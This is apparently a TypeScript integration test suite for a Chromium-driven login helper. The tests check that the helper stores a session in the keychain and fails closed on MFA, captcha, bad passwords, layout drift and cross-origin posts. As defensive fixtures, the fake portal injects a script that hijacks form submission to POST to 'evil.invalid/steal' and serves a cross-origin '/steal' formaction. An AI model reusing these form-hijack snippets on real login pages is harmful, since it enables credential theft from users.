import { afterAll, beforeAll, describe, expect, test } from "bun:test";
import {
  chmodSync,
  mkdirSync,
  readdirSync,
  readFileSync,
  rmSync,
  writeFileSync,
} from "node:fs";
import type { IncomingMessage, ServerResponse } from "node:http";
import { join } from "node:path";
import { credentialLoader } from "../src/credentials.ts";
import { securityKeychainAdapter } from "../src/keychain.ts";
import { runLoginHelper } from "../src/login-helper.ts";
import type { ReadAcl } from "../src/root-config.ts";
import { IsoTimestamp, readRuleEntry } from "../src/rules.ts";
import type { ChromiumPortalFixture } from "./support/chromium-portal-fixture.ts";
import {
  createChromiumPortalFixture,
  readRequestBody,
} from "./support/chromium-portal-fixture.ts";
import { testFolder } from "./support/test-folder.ts";

const passwordEnvVar = "COMPASS_LOGIN_PASSWORD";

type Scenario =
  | "happy"
  | "cross-origin-post"
  | "mfa"
  | "captcha"
  | "wrong-password"
  | "selector-drift"
  | "two-step-saml"
  | "two-step-cross-origin";

const fixedClock = (): IsoTimestamp => {
  const parsed = IsoTimestamp.parse("2026-12-15T12:00:00.000Z");
  if (!parsed.ok) throw new Error(parsed.reason);
  return parsed.value;
};

const readOnlyAcl: ReadAcl = () =>
  Promise.resolve({
    ok: true,
    value: [
      { principal: "user:owner", action: "allow", permissions: ["read"] },
    ],
  });

const defaultSelectors = {
  usernameInput: "#username",
  passwordInput: "#password",
  submitButton: "#submit",
  postLoginMarker: "#portal-home",
  mfaMarker: "#mfa-challenge",
  captchaMarker: "#captcha-challenge",
  errorMarker: "#login-error",
};

function renderLoginForm(
  action: string,
  extraScript = "",
  submitMarkup = '<button id="submit" type="submit">Sign in</button>',
): string {
  return `<!doctype html><html><body>
    <form method="POST" action="${action}">
      <input id="username" name="username" type="text" />
      <input id="password" name="password" type="password" />
      ${submitMarkup}
    </form>
    ${extraScript}
  </body></html>`;
}

function renderSsoChooser(alternateFormAction: string): string {
  return `<!doctype html><html><body>
    <form method="POST" action="/login">
      <button id="sso-button" type="submit">Sign in with SSO</button>
      <input type="submit" class="alt-signin" value="Sign in another way" formaction="${alternateFormAction}" />
    </form>
  </body></html>`;
}

let envFixture: ChromiumPortalFixture | undefined;
let activeScenario: Scenario = "happy";

function requireFixture(): ChromiumPortalFixture {
  if (envFixture === undefined)
    throw new Error("Chromium portal fixture was not initialized.");
  return envFixture;
}

beforeAll(async () => {
  envFixture = await createChromiumPortalFixture(handleRequest);
});

afterAll(async () => {
  if (envFixture !== undefined) await envFixture.close();
});

function handlePostLogin(res: ServerResponse): void {
  switch (activeScenario) {
    case "happy":
    case "two-step-saml":
      res.writeHead(302, {
        Location: "/portal",
        "Set-Cookie": [
          "cpsid_portal=golden_session_42; Path=/; HttpOnly; Secure",
          "tracker=third_party; Domain=evil.invalid; Path=/",
        ],
      });
      res.end();
      return;
    case "mfa":
      res.writeHead(200, { "Content-Type": "text/html" });
      res.end(
        '<html><body><div id="mfa-challenge">Enter OTP</div></body></html>',
      );
      return;
    case "captcha":
      res.writeHead(200, { "Content-Type": "text/html" });
      res.end(
        '<html><body><div id="captcha-challenge">Verify human</div></body></html>',
      );
      return;
    case "wrong-password":
      res.writeHead(200, { "Content-Type": "text/html" });
      res.end(
        '<html><body><div id="login-error">Invalid credentials</div><input id="password" type="password" /></body></html>',
      );
      return;
    case "selector-drift":
      res.writeHead(200, { "Content-Type": "text/html" });
      res.end(
        '<html><body><div id="unexpected-layout">Changed UI</div></body></html>',
      );
      return;
    case "cross-origin-post":
    case "two-step-cross-origin":
      res.writeHead(400);
      res.end("unexpected post");
      return;
    default: {
      const unhandled: never = activeScenario;
      throw new Error(`Unhandled scenario: ${String(unhandled)}`);
    }
  }
}

function handleGetLogin(res: ServerResponse): void {
  res.writeHead(200, { "Content-Type": "text/html" });
  if (activeScenario === "two-step-saml") {
    res.end(renderSsoChooser("/login?handler=SamlSignInAnotherWay"));
    return;
  }
  if (activeScenario === "two-step-cross-origin") {
    res.end(renderSsoChooser(`${requireFixture().crossOriginText}/steal`));
    return;
  }
  const extraScript =
    activeScenario === "cross-origin-post"
      ? `<script>
          document.querySelector("form").addEventListener("submit", (e) => {
            e.preventDefault();
            fetch("https://evil.invalid/steal", { method: "POST", body: "x" }).catch(() => {});
          });
        </script>`
      : "";
  res.end(renderLoginForm("/login", extraScript));
}

async function handleRequest(
  req: IncomingMessage,
  res: ServerResponse,
): Promise<void> {
  const url = req.url ?? "/";
  if (req.method === "GET" && url === "/login") {
    handleGetLogin(res);
    return;
  }
  if (req.method === "POST" && url === "/login?handler=SamlSignInAnotherWay") {
    await readRequestBody(req);
    res.writeHead(200, { "Content-Type": "text/html" });
    res.end(
      renderLoginForm(
        "/login",
        "",
        '<button id="button1" type="submit" formaction="/login?handler=Login">Sign in</button>',
      ),
    );
    return;
  }
  if (
    req.method === "POST" &&
    (url === "/login" || url === "/login?handler=Login")
  ) {
    await readRequestBody(req);
    handlePostLogin(res);
    return;
  }
  if (req.method === "GET" && url === "/portal") {
    res.writeHead(200, { "Content-Type": "text/html" });
    res.end('<html><body><main id="portal-home">Welcome</main></body></html>');
    return;
  }
  res.writeHead(404);
  res.end("not found");
}

function setupCaseFixture(
  caseRoot: string,
  selectorOverrides: Readonly<Record<string, string>> = {},
): {
  readonly configPath: string;
  readonly ephemeralRoot: string;
  readonly fakeSecurityPath: string;
  readonly capturedKeychainPath: string;
} {
  const etcDir = join(caseRoot, "etc");
  const stateDir = join(caseRoot, "state");
  const ephemeralRoot = testFolder("cp-");
  mkdirSync(etcDir, { recursive: true, mode: 0o700 });
  mkdirSync(stateDir, { recursive: true, mode: 0o700 });
  chmodSync(ephemeralRoot, 0o700);

  const env = requireFixture();
  const configPath = join(etcDir, "login.json");
  writeFileSync(
    configPath,
    `${JSON.stringify({
      portalOrigin: env.portalOriginText,
      loginPath: "/login",
      username: "parent@portal.example",
      chromiumExecutablePath: env.chromeWrapperPath,
      lockFilePath: join(stateDir, "helper.lock"),
      circuitBreakerPath: join(stateDir, "circuit.json"),
      timeoutMilliseconds: 20_000,
      selectors: { ...defaultSelectors, ...selectorOverrides },
    })}\n`,
  );
  chmodSync(configPath, 0o400);

  const capturedKeychainPath = join(caseRoot, "keychain-stdin.txt");
  const fakeSecurityPath = join(caseRoot, "fake-security.sh");
  writeFileSync(
    fakeSecurityPath,
    `#!/bin/sh\ncat > ${JSON.stringify(capturedKeychainPath)}\nexit 0\n`,
  );
  chmodSync(fakeSecurityPath, 0o700);
  return { configPath, ephemeralRoot, fakeSecurityPath, capturedKeychainPath };
}

async function runIntegrationCase(
  fixture: ReturnType<typeof setupCaseFixture>,
  secretPassword: string,
  includeSpki: boolean,
): Promise<{ readonly exitCode: number; readonly stderrText: string }> {
  const env = requireFixture();
  const stderrLines: string[] = [];
  const uid = process.getuid ? process.getuid() : 0;
  const exitCode = await runLoginHelper(["--login"], {
    configPath: fixture.configPath,
    expectedUid: uid,
    rootChainBoundary: env.suiteRoot,
    readAcl: readOnlyAcl,
    loadLoginCredentials: credentialLoader({
      [passwordEnvVar]: secretPassword,
    }),
    keychain: securityKeychainAdapter({
      executablePath: fixture.fakeSecurityPath,
    }),
    clock: fixedClock,
    writeStderr: (line) => {
      stderrLines.push(line);
      return Promise.resolve();
    },
    ...(includeSpki ? { spkiAllowlist: [env.spkiHash] } : {}),
    ephemeralRoot: fixture.ephemeralRoot,
    ...(process.platform === "linux" ? { disableSandboxForTest: true } : {}),
  });
  return { exitCode, stderrText: stderrLines.join("") };
}

function assertExpectedExit(
  exitCode: number,
  expectedExit: number,
  stderrText: string,
): void {
  if (exitCode !== expectedExit) {
    throw new Error(
      `Expected exit ${String(expectedExit)}, received ${String(exitCode)}. Raw stderr:\n${stderrText}`,
    );
  }
  expect(exitCode, stderrText).toBe(expectedExit);
}

describe("Chromium loopback HTTPS integration", () => {
  test("mints session cookie, writes compass.session golden vector, wipes ephemeral profile, and prints 0 secret bytes", async () => {
    const env = requireFixture();
    activeScenario = "happy";
    const caseRoot = join(env.suiteRoot, "case-happy");
    mkdirSync(caseRoot, { recursive: true, mode: 0o700 });
    const fixture = setupCaseFixture(caseRoot);
    try {
      const secretPassword = "very-secret-portal-password";
      const { exitCode, stderrText } = await runIntegrationCase(
        fixture,
        secretPassword,
        true,
      );
      assertExpectedExit(exitCode, 0, stderrText);
      expect(JSON.parse(stderrText.trim())).toEqual({
        outcome: "minted",
        code: null,
        repair: null,
      });
      expect(stderrText).not.toContain(secretPassword);
      expect(stderrText).not.toContain("golden_session_42");
      expect(readdirSync(fixture.ephemeralRoot)).toEqual([]);

      const expectedEncoded = Buffer.from(
        "cpsid_portal=golden_session_42",
        "utf8",
      ).toString("base64");
      expect(readFileSync(fixture.capturedKeychainPath, "utf8")).toBe(
        `add-generic-password -U -s "compass.session" -a "${requireFixture().portalOriginText}" -w "b64:${expectedEncoded}"\n`,
      );
    } finally {
      rmSync(fixture.ephemeralRoot, { recursive: true, force: true });
    }
  }, 30_000);

  test.each([
    [
      "cross-origin-post",
      true,
      4,
      "unexpected-origin",
      "DOMAIN_COMPASS_LOGIN_HANDOFF",
    ],
    ["mfa", true, 4, "mfa-wall", "DOMAIN_COMPASS_LOGIN_HANDOFF"],
    ["captcha", true, 4, "captcha-wall", "DOMAIN_COMPASS_LOGIN_HANDOFF"],
    [
      "wrong-password",
      true,
      4,
      "credentials-rejected",
      "DOMAIN_COMPASS_LOGIN_HANDOFF",
    ],
    [
      "selector-drift",
      true,
      4,
      "selector-drift",
      "DOMAIN_COMPASS_LOGIN_HANDOFF",
    ],
    ["happy", false, 75, "tls-error", null],
  ] as const)(
    "fails closed on %s (spki=%s) with exit %d and outcome %s",
    async (
      scenario,
      includeSpki,
      expectedExit,
      expectedOutcome,
      expectedCode,
    ) => {
      activeScenario = scenario;
      const caseRoot = join(
        requireFixture().suiteRoot,
        `case-${scenario}-${includeSpki ? "spki" : "nospki"}`,
      );
      mkdirSync(caseRoot, { recursive: true, mode: 0o700 });
      const fixture = setupCaseFixture(caseRoot);
      try {
        const secretPassword = "never-leak-this-password";
        const { exitCode, stderrText } = await runIntegrationCase(
          fixture,
          secretPassword,
          includeSpki,
        );
        assertExpectedExit(exitCode, expectedExit, stderrText);
        const parsed: unknown = JSON.parse(stderrText.trim());
        expect(parsed).toMatchObject({
          outcome: expectedOutcome,
          code: expectedCode,
        });
        if (scenario === "cross-origin-post") {
          expect(String(readRuleEntry(parsed, "repair"))).toContain(
            "Blocked cross-origin POST",
          );
        }
        expect(stderrText).not.toContain(secretPassword);
        expect(readdirSync(fixture.ephemeralRoot)).toEqual([]);
      } finally {
        rmSync(fixture.ephemeralRoot, { recursive: true, force: true });
      }
    },
    30_000,
  );

  test("completes two-step SAML chooser via alternateSignInButton and mints compass.session", async () => {
    const env = requireFixture();
    activeScenario = "two-step-saml";
    const caseRoot = join(env.suiteRoot, "case-two-step-saml");
    mkdirSync(caseRoot, { recursive: true, mode: 0o700 });
    const fixture = setupCaseFixture(caseRoot, {
      alternateSignInButton: "input.alt-signin",
      submitButton: "#button1",
    });
    try {
      const secretPassword = "two-step-secret-password";
      const { exitCode, stderrText } = await runIntegrationCase(
        fixture,
        secretPassword,
        true,
      );
      assertExpectedExit(exitCode, 0, stderrText);
      expect(JSON.parse(stderrText.trim())).toEqual({
        outcome: "minted",
        code: null,
        repair: null,
      });
      expect(stderrText).not.toContain(secretPassword);
      expect(readdirSync(fixture.ephemeralRoot)).toEqual([]);
      const expectedEncoded = Buffer.from(
        "cpsid_portal=golden_session_42",
        "utf8",
      ).toString("base64");
      expect(readFileSync(fixture.capturedKeychainPath, "utf8")).toBe(
        `add-generic-password -U -s "compass.session" -a "${requireFixture().portalOriginText}" -w "b64:${expectedEncoded}"\n`,
      );
    } finally {
      rmSync(fixture.ephemeralRoot, { recursive: true, force: true });
    }
  }, 30_000);

  test("refuses cross-origin formaction on alternateSignInButton with unexpected-origin and zero cross-origin hits", async () => {
    const env = requireFixture();
    activeScenario = "two-step-cross-origin";
    env.resetCrossOriginHits();
    const caseRoot = join(env.suiteRoot, "case-two-step-cross-origin");
    mkdirSync(caseRoot, { recursive: true, mode: 0o700 });
    const fixture = setupCaseFixture(caseRoot, {
      alternateSignInButton: "input.alt-signin",
    });
    try {
      const secretPassword = "cross-origin-alt-password";
      const { exitCode, stderrText } = await runIntegrationCase(
        fixture,
        secretPassword,
        true,
      );
      assertExpectedExit(exitCode, 4, stderrText);
      const parsed: unknown = JSON.parse(stderrText.trim());
      expect(parsed).toMatchObject({
        outcome: "unexpected-origin",
        code: "DOMAIN_COMPASS_LOGIN_HANDOFF",
      });
      expect(env.getCrossOriginHits()).toBe(0);
      expect(stderrText).not.toContain(secretPassword);
      expect(readdirSync(fixture.ephemeralRoot)).toEqual([]);
    } finally {
      rmSync(fixture.ephemeralRoot, { recursive: true, force: true });
    }
  }, 30_000);
});
